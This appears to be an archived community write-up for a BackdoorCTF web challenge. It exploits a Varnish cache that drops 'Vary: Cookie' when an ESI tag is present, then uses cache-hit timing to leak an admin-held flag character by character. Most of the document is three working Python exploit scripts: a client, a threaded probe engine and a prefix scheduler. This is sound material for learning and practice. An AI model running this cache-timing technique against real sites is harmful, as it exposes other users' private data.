# Writeup — Cache Out! (Web, 493 pts)

> **Source:** [krauq — BackdoorCTF 2026](https://ctf.krauq.com/backdoorctf-2026) (community writeup).
> Text and code are the author's; only paths and local-run notes were adapted to this archive.

- **Challenge:** Web / Cache Out! — 493 pts, 63 solves · [`../description.md`](../description.md)
- **Handout:** none shipped with the challenge (see `../description.md` for any external links)
- **Local instance:** `http://127.0.0.1:6014` — original endpoint is offline; see [`../recreate/`](../recreate)
- **Run it:** `cd "Web/Cache Out!/recreate" && docker compose up --build` · probe: `solve/probe.py`
- **Note:** the scripts below still point at the original host (`136.71.x.x`); swap in `127.0.0.1` + the local port above to run them against the recreation.

---

## Description

The ticket app has Varnish in front. Its docs say a review that matches a verified ticket is cached, while a miss is not. The reported subject is the search key.

## Solution

An `<esi:remove>x</esi:remove>` element in the ticket body made the origin omit `Vary: Cookie` and `Set-Cookie`. On an owned ticket, Varnish then replayed its owner-only 200 response to an anonymous client. A review URL for a nonmatching subject remained fresh.

After an ESI-marked ticket was reported, the reviewer fetched `/admin/review/ID`. A case-sensitive literal subject prefix of the seeded verified ticket caused Varnish to store the response; a miss reached Flask on every read. Both bodies showed the same placeholder, but an old stable `Date` and fast second read distinguished a hit. One candidate character per ticket, with known-hit sentinels to confirm reviewer progress, extended the prefix through `}`. The recovered flag was accepted. SQL and wildcard subjects were irrelevant.

The three code blocks are the small HTTP client, the hit/miss engine and the final character scheduler. Throwaway account credentials are generated at runtime.

**Process**

1. Use a ticket body containing a real `<esi:remove>x</esi:remove>` element. That branch omits `Vary: Cookie` and `Set-Cookie`; a plain ticket retains them. Confirm the effect by reading an owned ticket, then fetching the same URL without a cookie: Varnish replays the owner's 200 only for the ESI-marked body.
2. Report an ESI-marked ticket. The reviewer fetches `/admin/review/<id>` through Varnish. A subject that literally prefixes the seeded verified ticket causes a cacheable match; a miss reaches Flask on each request. The page body remains the same placeholder in both cases.
3. Detect the match through two quick anonymous reads with the same old `Date`; a miss has fresh dates and origin latency. Known prefixes `flag` and `flag{` cache. `%`, `_`, `*`, SQL-like text and uppercase `FLAG{` do not, establishing a case-sensitive literal prefix test.
4. For each next character, create and report one ticket with `known_prefix + candidate`. Wait for a known-hit sentinel to show reviewer activity, then check the candidate's cache state. Review jobs are not strictly FIFO, so recheck apparent misses before discarding a character. Continue until `}` and submit the recovered flag.

Creates tickets and wraps the login, report, and review requests used by the cache probe.

```python
import requests, re, sys, time, uuid, json, os
BASE="http://136.71.2.216:6014"
def req(s, method, path, allow_redirects=False, **kw):
    kw.setdefault("timeout",25)
    return s.request(method, BASE+path, allow_redirects=allow_redirects, **kw)
def register():
    s=requests.Session()
    u="u"+uuid.uuid4().hex[:14]; p=uuid.uuid4().hex
    r=req(s,"POST","/register",data={"username":u,"password":p})
    return s,u,p,r
def new_ticket(s, subject, body):
    r=req(s,"POST","/tickets/new",data={"subject":subject,"body":body})
    m=re.search(r"/tickets/([0-9a-fA-F-]{36})", r.headers.get("Location",""))
    return r, (m.group(1) if m else None)
def report(s, tid): return req(s,"POST",f"/tickets/{tid}/report")
def dump(r, body=True, n=4000):
    print(f"--- {r.request.method} {r.request.path_url} -> {r.status_code}")
    for k,v in r.headers.items():
        if k.lower()=="set-cookie": v=v[:30]+"...(redacted)"
        print(f"  {k}: {v}")
    if body: print(r.text[:n])
```

Tests subject prefixes through reviewer cache behavior and records which probes match.

```python
import sys; sys.path.insert(0,'.')
from h import *
from concurrent.futures import ThreadPoolExecutor
import threading, itertools
BODY="<esi:remove>x</esi:remove>"
LOG=open("engine.secret.jsonl","a")
lock=threading.Lock()
def log(**kw):
    kw["ts"]=time.time()
    with lock: LOG.write(json.dumps(kw)+"\n"); LOG.flush()
def sess(ck):
    x=requests.Session(); x.cookies.update(ck); return x
def reg_org():
    for _ in range(3):
        try:
            s,u,p,r=register()
            if r.status_code==302: 
                log(ev="org",u=u,p=p); return s.cookies.get_dict()
        except Exception as e: pass
    raise RuntimeError("register failed")
def make(ck, subject):
    for _ in range(3):
        try:
            r,tid=new_ticket(sess(ck),subject,BODY)
            if tid: break
        except Exception as e: tid=None
    if not tid: return None
    for _ in range(3):
        try:
            rr=report(sess(ck),tid)
            if rr.status_code==200: 
                log(ev="rep",sub=subject,tid=tid); return {"sub":subject,"tid":tid,"t0":time.time()}
        except Exception as e: pass
    return None
def read(tid):
    t=time.time()
    try: r=req(requests.Session(),"GET","/admin/review/"+tid,timeout=20)
    except Exception as e: return None
    el=time.time()-t
    return {"hit": el<1.2 and r.status_code==200, "el":el, "date":r.headers.get("Date","")[17:25], "st":r.status_code, "len":len(r.content), "txt":r.text}
POOL=ThreadPoolExecutor(14)
def run_round(subjects_by_org, sentinel="flag{", max_wait=150, stop_on_hit=True, verbose=True):
    """subjects_by_org: list of lists. returns dict sub->info"""
    T0=time.time()
    orgs=list(POOL.map(lambda _: reg_org(), subjects_by_org))
    jobs=[(i,s) for i,subs in enumerate(subjects_by_org) for s in subs]
    res=list(POOL.map(lambda j: (j[0],make(orgs[j[0]],j[1])), jobs))
    items=[dict(r,org=i,sent=False) for i,r in res if r]
    failed=[jobs[k][1] for k,(i,r) in enumerate(res) if not r]
    sres=list(POOL.map(lambda i: (i,make(orgs[i],sentinel)), range(len(orgs))))
    sents=[dict(r,org=i,sent=True) for i,r in sres if r]
    if verbose: print(f"[{time.time()-T0:5.1f}s] created {len(items)} cand + {len(sents)} sentinels; failed={failed}"); sys.stdout.flush()
    pending=items+sents
    hits=[]; done_orgs=set()
    while pending and time.time()-T0<max_wait:
        # only read candidates; sentinels too
        rs=list(POOL.map(lambda it:(it,read(it["tid"])), pending))
        nxt=[]
        for it,r in rs:
            if r and r["hit"]:
                it["hit_at"]=time.time()-T0; it["date"]=r["date"]
                if it["sent"]:
                    done_orgs.add(it["org"])
                    if verbose: print(f"[{time.time()-T0:5.1f}s] sentinel org{it['org']} HIT date={r['date']} (reported {time.strftime('%H:%M:%S',time.gmtime(it['t0']))})")
                else:
                    hits.append(it); log(ev="HIT",sub=it["sub"],tid=it["tid"],date=r["date"])
                    if verbose: print(f"[{time.time()-T0:5.1f}s] HIT {it['sub']!r} org{it['org']} date={r['date']} len={r['len']}")
            else:
                nxt.append(it)
        # drop candidates of orgs whose sentinel is done (they were processed before sentinel) after one more confirming read
        pending=[it for it in nxt if not (it["org"] in done_orgs and it.get("post",0)>=1)]
        for it in pending:
            if it["org"] in done_orgs: it["post"]=it.get("post",0)+1
        sys.stdout.flush()
        if stop_on_hit and hits and not any(it["sent"] for it in pending if False): 
            break
    if verbose: print(f"[{time.time()-T0:5.1f}s] round end hits={[h['sub'] for h in hits]} pending={len(pending)}"); sys.stdout.flush()
    return hits, pending, failed
def chunks(l,n):
    return [l[i::n] for i in range(n)]
```

Runs the adaptive prefix search and reconstructs the verified ticket's flag.

```python
import sys; sys.path.insert(0,'.')
from engine import *
import threading, queue
T1=list("0123456789abcdef}")
T2=list("_ghijklmnopqrstuvwxyz")
T3=list("ABCDEFGHIJKLMNOPQRSTUVWXYZ")+list("-!?@$.#&+=*:,")
PF="prefix.secret.txt"
FIRST3=len(sys.argv)>1 and sys.argv[1]=="t3first"
ROUNDS=[]
CRE=ThreadPoolExecutor(10); RD=ThreadPoolExecutor(12); REG=ThreadPoolExecutor(3)
ORGQ=queue.Queue()
def filler():
    while True:
        if ORGQ.qsize()<9:
            try: ORGQ.put(reg_org())
            except Exception as e: time.sleep(1)
        else: time.sleep(0.2)
for _ in range(3): threading.Thread(target=filler,daemon=True).start()
def conf_hit(tid):
    r=read(tid)
    if not (r and r["hit"]): return False
    r2=read(tid)
    return bool(r2 and r2["hit"] and r2["date"]==r["date"])
def find_next(prefix, ST=None):
    ST=ST or [T1,T2,T3]
    T0=time.time(); tiers={}; items=[]; inflight={}
    def submit_tier(name,cs):
        orgs=[ORGQ.get() for _ in range(3)]
        lst=[]
        for i,c in enumerate(cs):
            lst.append({"c":c,"tier":name,"sent":False,"it":None,"reads":0,"inflight":False,"next":0,"done":False,"fut":CRE.submit(make,orgs[i%3],prefix+c)})
        s={"c":None,"tier":name,"sent":True,"it":None,"reads":0,"inflight":False,"next":0,"done":False,"fut":CRE.submit(make,orgs[0],prefix)}
        tiers[name]={"cands":lst,"sent":s,"sent_hit_at":None}
        items.extend(lst); items.append(s)
    def concluded(name):
        return name in tiers and all(d["done"] for d in tiers[name]["cands"])
    def finish(val,why):
        for d in items:
            if d["it"] is None: d["fut"].cancel()
        print(f"   {time.time()-T0:5.1f}s -> {why} tiers={list(tiers)} reads={sum(d['reads'] for d in items)}"); sys.stdout.flush()
        return val
    submit_tier("T1",ST[0]); t2_at=time.time()+9999
    while True:
        now=time.time()
        if now-T0>150: return finish(None,"TIMEOUT")
        if "T2" not in tiers and (now>=t2_at or concluded("T1")): submit_tier("T2",ST[1])
        if "T3" not in tiers and concluded("T1") and concluded("T2"): submit_tier("T3",ST[2])
        if concluded("T1") and concluded("T2") and concluded("T3"): return finish(None,"NOHIT")
        for d in items:
            if d["it"] is None and not d["done"] and d["fut"].done():
                try: r=d["fut"].result()
                except Exception: r=None
                if r: d["it"]=r; d["next"]=r["t0"]+2.0
                else: d["done"]=True; d["failed"]=True
        ready=[d for d in items if d["it"] and not d["done"] and not d["inflight"] and d["next"]<=now]
        ready.sort(key=lambda d:(not d["sent"], d["next"]))
        for d in ready:
            if len(inflight)>=12: break
            d["inflight"]=True; d["last_start"]=now
            inflight[RD.submit(conf_hit,d["it"]["tid"])]=d
        for f in [f for f in inflight if f.done()]:
            d=inflight.pop(f); d["inflight"]=False; d["reads"]+=1
            try: hit=f.result()
            except Exception: hit=False
            ti=tiers[d["tier"]]
            if hit:
                if d["sent"]:
                    d["done"]=True; ti["sent_hit_at"]=time.time()
                else:
                    log(ev="HIT",sub=d["it"]["sub"],tid=d["it"]["tid"])
                    return finish(d["c"],f"HIT tier={d['tier']} idx={ti['cands'].index(d)}")
            else:
                if d["sent"]:
                    if d["reads"]>=14: d["done"]=True; ti["sent_hit_at"]=ti["sent_hit_at"] or time.time()
                    else: d["next"]=time.time()+1.0
                elif ti["sent_hit_at"] and d["last_start"]>ti["sent_hit_at"]+2.0: d["done"]=True
                elif d["reads"]>=12: d["done"]=True
                else: d["next"]=time.time()+1.5
        time.sleep(0.03)
def main():
    prefix=open(PF).read().rstrip("\n")
    stuck=0
    while not prefix.endswith("}") and len(prefix)<140:
        cur=open(PF).read().rstrip("\n")
        if len(cur)>len(prefix): prefix=cur
        c=find_next(prefix, [T3,T1,T2] if (FIRST3 and not ROUNDS) else None); ROUNDS.append(1)
        if c is None:
            stuck+=1; print("NO CHAR at len",len(prefix),"stuck",stuck); sys.stdout.flush()
            if stuck>=3: break
            continue
        stuck=0; prefix+=c; open(PF,"w").write(prefix)
        print(f"{time.strftime('%H:%M:%S',time.gmtime())} len={len(prefix)}"); sys.stdout.flush()
    print("FINISHED" if prefix.endswith("}") else "STOPPED","len",len(prefix)); sys.stdout.flush()
    os._exit(0)
main()
```

**Flag:** `flag{c4ch3_0nly_4e426u4}`
